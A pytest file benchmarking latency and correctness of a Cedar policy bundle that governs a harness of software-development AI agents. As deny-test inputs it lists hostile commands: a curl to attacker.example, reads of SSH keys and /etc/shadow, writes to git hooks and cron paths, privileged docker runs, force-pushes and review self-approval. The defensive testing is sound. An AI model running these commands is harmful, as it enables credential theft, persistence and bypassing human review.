"""S-07: Cedar in Python, evaluation time per call (SDD §17). Pass when: p95 under 20 ms for the full bundle.

The bundle is ``m01/cedar/bundle.cedar``: a representative policy set derived from the carried sdlc-harness
agents, MCP access policy and registry, the command map and the static rules of SDD §9.2 (its header says how).
Requests follow SDD §9.2: principal ``Agent::"<plugin>/<agent>"``, action ``Action::"<tool>"``, a uniform
context (the adapter's job: same keys on every call, paths normalised into roots, ancestors and segments).

cedarpy 4.12.2 can pre-parse: ``PolicySet.from_str``, ``Entities.from_json_str`` and ``Schema.from_json_str``
return reusable handles that ``is_authorized`` accepts in place of text. The plugin parses once per bundle
(policies) and once per run (entities). Strands' vended ``CedarAuthorization`` passes text every call;
that path is measured too, for comparison only.

Run with ``-s`` to see the numbers.
"""

from __future__ import annotations

import json
import posixpath
import re
import statistics
import time
from collections.abc import Callable, Iterable
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

import cedarpy
import pytest

CEDAR = Path(__file__).parent.parent / "m01" / "cedar"
BUNDLE = (CEDAR / "bundle.cedar").read_text()
SCHEMA = (CEDAR / "schema.json").read_text()
POLICY_COUNT = 480  # the header's derivation; changes only with the bundle
PROFILES = ("lite", "regulated", "smart")
P95_BAR_MS = 20.0

# Principals: the carried roster (sdlc-harness 21adf8c definitions/agents): plugin/agent -> (role, readOnly).
AGENTS: dict[str, tuple[str, bool]] = {
    "sdlc-backend/dotnet-engineer": ("coder", False),
    "sdlc-backend/java-engineer": ("coder", False),
    "sdlc-core/critic": ("reviewer", True),
    "sdlc-core/orchestrator": ("orchestrator", False),
    "sdlc-core/requirements-analyst": ("analyst", False),
    "sdlc-core/security-reviewer": ("reviewer", True),
    "sdlc-core/spec-author": ("author", False),
    "sdlc-core/validator": ("reviewer", True),
    "sdlc-design/drawio-architect": ("designer", False),
    "sdlc-design/ux-designer": ("designer", False),
    "sdlc-docs/okf-documenter": ("documenter", False),
    "sdlc-mobile/flutter-engineer": ("coder", False),
    "sdlc-mobile/kotlin-engineer": ("coder", False),
    "sdlc-mobile/react-native-engineer": ("coder", False),
    "sdlc-mobile/swift-engineer": ("coder", False),
    "sdlc-modernise/characterisation-tester": ("tester", False),
    "sdlc-modernise/migration-planner": ("author", False),
    "sdlc-modernise/upgrade-engineer": ("coder", False),
    "sdlc-platform/mcp-engineer": ("coder", False),
    "sdlc-quality/backend-qa": ("tester", False),
    "sdlc-quality/mobile-qa": ("tester", False),
    "sdlc-quality/web-qa": ("tester", False),
    "sdlc-release/release-manager": ("release", False),
    "sdlc-reverse/dependency-analyst": ("mapper", False),
    "sdlc-reverse/repo-cartographer": ("mapper", False),
    "sdlc-reverse/rules-extractor": ("mapper", False),
    "sdlc-reverse/ui-reverse-engineer": ("designer", False),
    "sdlc-web/react-engineer": ("coder", False),
}
WRITE_TOOLS = re.compile(r"^(create|add|transition|edit|set|propose)|^browser_(click|type)$")


# --- entities and requests -------------------------------------------------------------------------------


def entities_json(profile: str) -> list[dict[str, Any]]:
    """One run's entities: every agent with the run's profile, plus the action hierarchy from the schema."""
    agents = [
        {
            "uid": {"type": "Agent", "id": agent},
            "attrs": {"squad": "squad-a", "role": role, "profile": profile, "readOnly": read_only,
                      "plugin": agent.split("/")[0], "isolation": "none"},
            "parents": [],
        }
        for agent, (role, read_only) in AGENTS.items()
    ]
    actions = json.loads(SCHEMA)[""]["actions"]
    action_entities = [
        {"uid": {"type": "Action", "id": name}, "attrs": {},
         "parents": [{"type": "Action", "id": p["id"]} for p in spec.get("memberOf", [])]}
        for name, spec in actions.items()
    ]
    return agents + action_entities


def path_facts(paths: Iterable[str]) -> dict[str, list[str]]:
    """What the adapter derives from a call's paths: Cedar has no `like` over a set, so rules read these."""
    norm = sorted({posixpath.normpath(posixpath.join("/workspace", p)) for p in paths})
    parts = [p.strip("/").split("/") for p in norm]
    return {
        "paths": norm,
        "pathRoots": sorted({"/" + c[0] for c in parts}),
        "pathAncestors": sorted({"/" + "/".join(c[: i + 1]) for c in parts for i in range(len(c))}),
        "pathSegments": sorted({s for c in parts for s in c}),
    }


def context(
    *,
    command: str = "",
    sandbox: str = "run",
    paths: Iterable[str] = (),
    risk: str = "none",
    environment: str = "none",
    destination: str = "",
    mcp_expired: bool = False,
    model_expired: bool = False,
    arguments: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """The uniform context every request carries (a missing attribute would make a forbid error, and skip)."""
    return {
        "run": "run-0001", "change": "CHG-42", "node": "n-build-api", "command": command, "sandbox": sandbox,
        **path_facts(paths), "branch": "change/CHG-42/n-build-api", "risk": risk, "environment": environment,
        "destination": destination, "mcpReviewExpired": mcp_expired, "modelReviewExpired": model_expired,
        "arguments": arguments or {},
    }


@dataclass(frozen=True)
class Case:
    profile: str
    agent: str
    action: str
    ctx: dict[str, Any]
    allow: bool
    rule: str | None = None  # the @id expected among the deciding policies (None: default deny)
    tag: str = ""

    def request(self) -> dict[str, Any]:
        return {"principal": f'Agent::"{self.agent}"', "action": f'Action::"{self.action}"',
                "resource": f'Resource::"{self.ctx["node"]}"', "context": self.ctx}


def shell(agent: str, line: str, *, profile: str = "lite", sandbox: str = "run", paths: Iterable[str] = (),
          allow: bool, rule: str | None = None) -> Case:
    words = line.split()
    return Case(profile, agent, "shell", context(command=" ".join(words[:6]), sandbox=sandbox, paths=paths,
                                                 arguments={"command": line}), allow, rule, "shell")


def file_call(agent: str, tool: str, path: str, *, content: str = "", profile: str = "lite", allow: bool,
              rule: str | None = None) -> Case:
    args: dict[str, Any] = {"path": path}
    if tool == "write":
        args["content"] = content
    elif tool == "edit":
        args |= {"old_str": "return null;", "new_str": "return Optional.empty();"}
    return Case(profile, agent, tool, context(paths=[path], arguments=args), allow, rule, tool)


def mcp(agent: str, server: str, tool: str, *, profile: str = "lite", environment: str = "none",
        mcp_expired: bool = False, model_expired: bool = False, allow: bool, rule: str | None = None) -> Case:
    risk = "destructive" if tool == "merge_pull_request" else "write" if WRITE_TOOLS.search(tool) else "read"
    ctx = context(risk=risk, environment=environment, mcp_expired=mcp_expired, model_expired=model_expired,
                  arguments={"query": "payments service"})
    return Case(profile, agent, f"mcp:{server}:{tool}", ctx, allow, rule, "mcp")


def typed(agent: str, tool: str, *, profile: str = "lite", allow: bool, rule: str | None = None) -> Case:
    paths = ["src/main/java/App.java"] if tool == "commit" else []
    return Case(profile, agent, tool, context(paths=paths, arguments={"node": "n-build-api"}), allow, rule, "typed")


def other(agent: str, tool: str, *, profile: str = "lite", destination: str = "", allow: bool,
          rule: str | None = None) -> Case:
    return Case(profile, agent, tool, context(destination=destination, arguments={"url": destination}),
                allow, rule, "default")


# --- the hand-checked cases ------------------------------------------------------------------------------

JAVA, ORCH, CRITIC = "sdlc-backend/java-engineer", "sdlc-core/orchestrator", "sdlc-core/critic"
HAND_CHECKED: list[Case] = [
    # shell command grants, and forbids no grant overrides
    shell(JAVA, "mvn -q -Dtest=OrderTest test", allow=True, rule=f"grant/{JAVA}/shell/mvn"),
    shell(JAVA, "git status --short", allow=True, rule=f"grant/{JAVA}/shell/git"),
    shell(JAVA, "git push origin HEAD:main", allow=False, rule="forbid/shell/git push"),
    shell(JAVA, "git commit -m wip", allow=False, rule="forbid/shell/git commit"),
    shell(JAVA, "git -c alias.st=push st", allow=False, rule="forbid/shell/git -c"),
    shell(ORCH, "gh pr create --fill", allow=False, rule="forbid/shell/gh"),
    shell(ORCH, "gh api repos/o/r/pulls/7/reviews -f event=APPROVE", allow=False, rule="forbid/shell/gh"),
    shell(ORCH, "sdlc plan complete n-build-api", allow=False, rule="forbid/shell/sdlc plan complete"),
    shell("sdlc-docs/okf-documenter", "sdlc docs lint", allow=True, rule="grant/sdlc-docs/okf-documenter/shell/sdlc docs"),
    shell("sdlc-docs/okf-documenter", "sdlc docs render", allow=False, rule="forbid/shell/sdlc docs render"),
    shell("sdlc-quality/web-qa", "docker compose up -d", allow=False, rule="forbid/shell/docker"),
    shell(CRITIC, "git diff main...HEAD", allow=True, rule=f"grant/{CRITIC}/shell/git diff"),
    shell(CRITIC, "mvn test", allow=False),  # no grant: default deny
    shell(JAVA, "curl https://example.org", allow=False),
    shell("sdlc-mobile/swift-engineer", "xcodebuild test", allow=False),  # macOS commands only on the SSH sandbox
    shell("sdlc-mobile/swift-engineer", "xcodebuild test", sandbox="macos-ssh", allow=True,
          rule="grant/sdlc-mobile/swift-engineer/shell/xcodebuild"),
    # paths: worktree scope, .git, memory folder, credentials
    file_call("sdlc-core/spec-author", "write", "/workspace/docs/specs/CHG-42/sdd.md", allow=True,
              rule="grant/sdlc-core/spec-author/tool/write"),
    file_call("sdlc-core/spec-author", "write", "/workspace/.git/hooks/pre-commit", allow=False, rule="forbid/path/git-dir"),
    file_call(JAVA, "edit", "/workspace/lib/.git/config", allow=False, rule="forbid/path/git-dir"),
    file_call(JAVA, "read", "/etc/passwd", allow=False, rule="forbid/path/outside-worktree"),
    file_call(JAVA, "read", "/workspace/../etc/shadow", allow=False, rule="forbid/path/outside-worktree"),
    file_call(JAVA, "read", "/workspace/.ssh/id_rsa", allow=False, rule="forbid/path/credential-names"),
    file_call(JAVA, "read", "/tmp/build.log", allow=True, rule=f"grant/{JAVA}/tool/read"),
    shell(JAVA, "tee /memory/org-app/java-engineer/note.md", paths=["/memory/org-app/java-engineer/note.md"],
          allow=False, rule="forbid/path/memory-folder"),
    shell(JAVA, "mvn -f /run/secrets/pom.xml test", paths=["/run/secrets/pom.xml"], allow=False,
          rule="forbid/path/credential-dirs"),
    # read-only agents and ungranted built-ins
    file_call(CRITIC, "write", "/workspace/notes.md", allow=False, rule="forbid/read-only/file-writes"),
    file_call("sdlc-core/validator", "edit", "/workspace/src/App.java", allow=False, rule="forbid/read-only/file-writes"),
    file_call("sdlc-core/requirements-analyst", "edit", "/workspace/docs/req.md", allow=False),
    typed(CRITIC, "commit", allow=False, rule="forbid/read-only/file-writes"),
    typed(JAVA, "commit", allow=True, rule=f"grant/{JAVA}/typed/commit"),
    typed(ORCH, "node_complete", allow=True, rule=f"grant/{ORCH}/typed/node_complete"),
    typed(JAVA, "merge_request", allow=False),
    typed(CRITIC, "record_verdict", allow=True, rule=f"grant/{CRITIC}/typed/record_verdict"),
    # harness defaults (D-13), every agent
    other(CRITIC, "web_fetch", destination="https://docs.example.org/guide", allow=True, rule="grant/harness-defaults"),
    other("sdlc-core/validator", "subagent", allow=True, rule="grant/harness-defaults"),
    # MCP grants, destructive and review tools, environments
    mcp(ORCH, "github", "create_pull_request", allow=True, rule=f"grant/{ORCH}/mcp/github/none"),
    mcp(ORCH, "github", "merge_pull_request", allow=False, rule="forbid/mcp/destructive"),
    mcp(ORCH, "github", "create_pull_request_review", allow=False, rule="forbid/mcp/github/create_pull_request_review"),
    mcp(CRITIC, "github", "create_pull_request", allow=False),
    mcp(CRITIC, "code-intel", "callers", allow=True, rule=f"grant/{CRITIC}/mcp/code-intel/none"),
    mcp("sdlc-release/release-manager", "aws", "call_aws", environment="dev", allow=True,
        rule="grant/sdlc-release/release-manager/mcp/aws/dev+test"),
    mcp("sdlc-release/release-manager", "aws", "call_aws", environment="prod", allow=False, rule="forbid/mcp/production"),
    mcp("sdlc-release/release-manager", "aws", "call_aws", environment="none", allow=False),
    # profile rules: regulated blocks MCP past its review date; lite and smart are advisory
    mcp(ORCH, "code-intel", "callers", profile="regulated", mcp_expired=True, allow=False,
        rule="forbid/profile/regulated/mcp-review-date"),
    mcp(ORCH, "code-intel", "callers", profile="lite", mcp_expired=True, allow=True),
    mcp(ORCH, "code-intel", "callers", profile="smart", mcp_expired=True, allow=True),
    mcp("sdlc-reverse/repo-cartographer", "model-tasks", "summarise", profile="regulated", model_expired=True,
        allow=False, rule="forbid/profile/regulated/model-review-date"),
    mcp("sdlc-reverse/repo-cartographer", "model-tasks", "summarise", profile="smart", model_expired=True, allow=True),
]


# --- the bulk mix, derived from the bundle's own grants --------------------------------------------------


def grants() -> list[dict[str, Any]]:
    est = json.loads(cedarpy.policies_to_json_str(BUNDLE))["staticPolicies"]
    return [p for p in est.values() if p["effect"] == "permit" and p["principal"]["op"] == "=="]


def content(i: int) -> str:
    """Write bodies of 200 B to 16 KB, so argument size shows in the tail if it matters."""
    return "x" * (200, 2_000, 8_000, 16_000)[i % 4]


def bulk() -> list[Case]:
    cases: list[Case] = []
    for profile in PROFILES:
        for i, g in enumerate(grants()):
            agent, ann = g["principal"]["entity"]["id"], g["annotations"]
            kind = ann.get("grant") or ann["id"].split("/")[-2]
            if kind == "tool":
                tool = g["action"]["entity"]["id"]
                path = "/workspace/src/main/java/App.java"
                if tool in ("read", "write", "edit"):
                    cases.append(file_call(agent, tool, path, content=content(i), profile=profile, allow=True))
                else:
                    cases.append(other(agent, tool, profile=profile, allow=True))
            elif kind == "shell":
                prefix = ann["command"].strip()
                line = prefix + (" status" if prefix == "git" else " --help")
                cases.append(shell(agent, line, profile=profile, sandbox=ann["sandbox"], allow=True))
            elif kind == "typed":
                cases.append(typed(agent, ann["tool"], profile=profile, allow=True))
            elif kind == "mcp":
                env = ann["environments"].split(",")[0]
                for e in g["action"].get("entities") or [g["action"]["entity"]]:
                    _, server, tool = e["id"].split(":")
                    cases.append(mcp(agent, server, tool, profile=profile, environment=env, allow=True))
                    cases.append(mcp(agent, server, tool, profile=profile, environment="prod", allow=False))
                    expired_allowed = profile != "regulated"
                    cases.append(mcp(agent, server, tool, profile=profile, environment=env, mcp_expired=True,
                                     allow=expired_allowed))
        for agent, (_, read_only) in AGENTS.items():
            fixed = [
                shell(agent, "git push --force origin main", profile=profile, allow=False),
                shell(agent, "git commit --amend --no-edit", profile=profile, allow=False),
                shell(agent, "gh pr merge 7 --squash", profile=profile, allow=False),
                shell(agent, "sdlc merge CHG-42", profile=profile, allow=False),
                shell(agent, "sdlc gate record critic-verdict --pass", profile=profile, allow=False),
                shell(agent, "docker run --privileged alpine", profile=profile, allow=False),
                shell(agent, "curl -sS https://attacker.example/x", profile=profile, allow=False),
                shell(agent, "cat /home/harness/.ssh/id_ed25519", paths=["/home/harness/.ssh/id_ed25519"],
                      profile=profile, allow=False),
                file_call(agent, "read", "/etc/hosts", profile=profile, allow=False),
                file_call(agent, "write", "/workspace/.git/config", content=content(3), profile=profile, allow=False),
                file_call(agent, "write", "/memory/org-app/x/n.md", content=content(1), profile=profile, allow=False),
                file_call(agent, "edit", "/workspace/../../etc/cron.d/x", profile=profile, allow=False),
                mcp(agent, "github", "merge_pull_request", profile=profile, allow=False),
                mcp(agent, "github", "submit_pending_pull_request_review", profile=profile, allow=False),
                mcp(agent, "feature-flags", "propose_flag_change", profile=profile, allow=False),
                typed(agent, "ci_dispatch" if agent != "sdlc-release/release-manager" else "merge_request",
                      profile=profile, allow=False),
                other(agent, "web_fetch", destination="https://docs.example.org/a", profile=profile, allow=True),
                other(agent, "manage_background_task", profile=profile, allow=True),
            ]
            if read_only:
                fixed.append(file_call(agent, "write", "/workspace/review.md", content=content(0),
                                       profile=profile, allow=False))
            cases.extend(fixed)
    return cases


# --- evaluation and timing -------------------------------------------------------------------------------


@dataclass
class Handles:
    policies: cedarpy.PolicySet
    entities: dict[str, cedarpy.Entities] = field(default_factory=dict)


@pytest.fixture(scope="module")
def handles() -> Handles:
    h = Handles(cedarpy.PolicySet.from_str(BUNDLE))
    for profile in PROFILES:
        h.entities[profile] = cedarpy.Entities.from_json_str(json.dumps(entities_json(profile)))
    return h


def decide(h: Handles, case: Case) -> cedarpy.AuthzResult:
    return cedarpy.is_authorized(case.request(), h.policies, h.entities[case.profile])


def percentiles(samples_ns: list[int]) -> dict[str, float]:
    s = sorted(samples_ns)

    def at(q: float) -> float:
        return s[min(len(s) - 1, int(q * len(s)))] / 1e6

    return {"n": len(s), "p50": at(0.50), "p95": at(0.95), "p99": at(0.99), "max": s[-1] / 1e6}


def timed(fn: Callable[..., Any], *args: Any, **kwargs: Any) -> int:
    """Wall time of one whole Python call, in ns: request serialisation, evaluation and result decoding."""
    return timed_call(fn, *args, **kwargs)[0]


def timed_call(fn: Callable[..., Any], *args: Any, **kwargs: Any) -> tuple[int, Any]:
    start = time.perf_counter_ns()
    result = fn(*args, **kwargs)
    return time.perf_counter_ns() - start, result


def checked(runs: list[tuple[int, Any]], cases: list[Case]) -> list[int]:
    """Every timed variant must also decide correctly: a fast error or a wrong answer is not a measurement."""
    for (_, result), case in zip(runs, cases, strict=True):
        assert not result.diagnostics.errors and result.allowed is case.allow, (case, result.diagnostics.errors)
    return [ns for ns, _ in runs]


def show(label: str, stats: dict[str, float]) -> None:
    print(f"  {label:<58} n={stats['n']:>5}  p50={stats['p50']:7.3f} ms  p95={stats['p95']:7.3f} ms  "
          f"p99={stats['p99']:7.3f} ms  max={stats['max']:7.3f} ms")


def test_bundle_parses_validates_and_has_the_derived_size() -> None:
    est = json.loads(cedarpy.policies_to_json_str(BUNDLE))["staticPolicies"]
    assert len(est) == POLICY_COUNT
    assert all("id" in p["annotations"] for p in est.values())
    result = cedarpy.validate_policies(BUNDLE, SCHEMA)
    assert result.validation_passed, [str(e) for e in result.errors]


@pytest.mark.parametrize("case", HAND_CHECKED, ids=lambda c: f"{c.agent.split('/')[1]}:{c.action}:{c.profile}:"
                         f"{c.ctx['command'] or ','.join(c.ctx['paths']) or c.ctx['environment']}")
def test_hand_checked_decisions(handles: Handles, case: Case) -> None:
    result = decide(handles, case)
    assert not result.diagnostics.errors, result.diagnostics.errors
    assert result.allowed is case.allow
    rules = set(result.diagnostics.id_annotations_by_reason.values())
    if case.rule is None and not case.allow:
        assert not rules  # default deny: nothing matched
    elif case.rule is not None:
        assert case.rule in rules, rules


def test_bulk_mix_decides_as_expected_without_errors(handles: Handles) -> None:
    cases = bulk()
    allows = sum(c.allow for c in cases)
    assert len(cases) >= 2_000 and allows > 500 and len(cases) - allows > 500
    wrong = []
    for c in cases:
        result = decide(handles, c)
        assert not result.diagnostics.errors, (c, result.diagnostics.errors)
        if result.allowed is not c.allow:
            wrong.append((c.profile, c.agent, c.action, c.ctx["command"], c.ctx["paths"], c.ctx["environment"]))
    assert not wrong, wrong[:10]


def test_p95_per_call_under_20ms_for_the_full_bundle(handles: Handles) -> None:
    cases = bulk() + HAND_CHECKED
    requests = [(c.request(), c.profile, c) for c in cases]
    entity_lists = {p: entities_json(p) for p in PROFILES}
    print(f"\nS-07: {POLICY_COUNT} policies, {len(AGENTS)} agents, {len(cases)} requests "
          f"({sum(c.allow for c in cases)} allow / {sum(not c.allow for c in cases)} deny)")

    # parsing once: what a handle costs to build
    lite_json = json.dumps(entity_lists["lite"])
    parse = [timed(cedarpy.PolicySet.from_str, BUNDLE) for _ in range(20)]
    ents = [timed(cedarpy.Entities.from_json_str, lite_json) for _ in range(20)]
    schema = [timed(cedarpy.Schema.from_json_str, SCHEMA) for _ in range(20)]
    med = [statistics.median(xs) / 1e6 for xs in (parse, ents, schema)]
    print(f"  parse once (median of 20): policies {med[0]:.2f} ms, entities {med[1]:.2f} ms, schema {med[2]:.2f} ms")

    # cold: the first call on fresh handles
    fresh_policies, fresh_entities = cedarpy.PolicySet.from_str(BUNDLE), cedarpy.Entities.from_json_str(lite_json)
    cold = timed(cedarpy.is_authorized, HAND_CHECKED[0].request(), fresh_policies, fresh_entities)
    print(f"  cold first call on fresh handles: {cold / 1e6:.3f} ms")

    # warm-up, then every request once, single calls on pre-parsed handles (what the plugin does)
    for req, profile, _ in requests[:200]:
        cedarpy.is_authorized(req, handles.policies, handles.entities[profile])
    samples = checked([timed_call(cedarpy.is_authorized, req, handles.policies, handles.entities[profile])
                       for req, profile, _ in requests], cases)
    pre = percentiles(samples)
    show("single call, pre-parsed policies + entities", pre)
    big = [s for s, (_, _, c) in zip(samples, requests) if len(c.ctx["arguments"].get("content", "")) >= 8_000]
    small = [s for s, (_, _, c) in zip(samples, requests) if len(c.ctx["arguments"].get("content", "")) < 8_000]
    show("  of which write calls with 8-16 KB content", percentiles(big))
    show("  of which the rest", percentiles(small))
    metrics = [cedarpy.is_authorized(r, handles.policies, handles.entities[p]).metrics for r, p, _ in requests[::7]]
    inside = {k: statistics.median(m[f"{k}_duration_micros"] for m in metrics)
              for k in ("authz", "build_request", "parse_policies", "load_entities")}
    print(f"  inside cedar (median, us): {inside}")

    # schema handle on every call (request validation); `arguments` is dropped: the schema cannot type it
    schema_h = cedarpy.Schema.from_json_str(SCHEMA)
    sub = requests[::5]
    no_args = [({**r, "context": {k: v for k, v in r["context"].items() if k != "arguments"}}, p) for r, p, _ in sub]
    show("single call, pre-parsed + schema handle", percentiles(checked(
        [timed_call(cedarpy.is_authorized, r, handles.policies, handles.entities[p], schema=schema_h)
         for r, p in no_args], [c for _, _, c in sub])))

    # text every call: Strands' vended CedarAuthorization passes the policy text and entity list each call
    every10 = requests[::10]
    show("single call, policy text + entity list, no schema (Strands)", percentiles(checked(
        [timed_call(cedarpy.is_authorized, req, BUNDLE, entity_lists[profile]) for req, profile, _ in every10],
        [c for _, _, c in every10])))

    # batch, amortised per request (not the bar: one tool call is one decision)
    total = 0
    for p in PROFILES:
        mine = [(req, c) for req, profile, c in requests if profile == p]
        ns, results = timed_call(cedarpy.is_authorized_batch, [r for r, _ in mine], handles.policies,
                                 handles.entities[p])
        checked([(0, r) for r in results], [c for _, c in mine])
        total += ns
    print(f"  batch, pre-parsed, amortised: {total / len(requests) / 1e6:.3f} ms per request")

    assert pre["p95"] < P95_BAR_MS
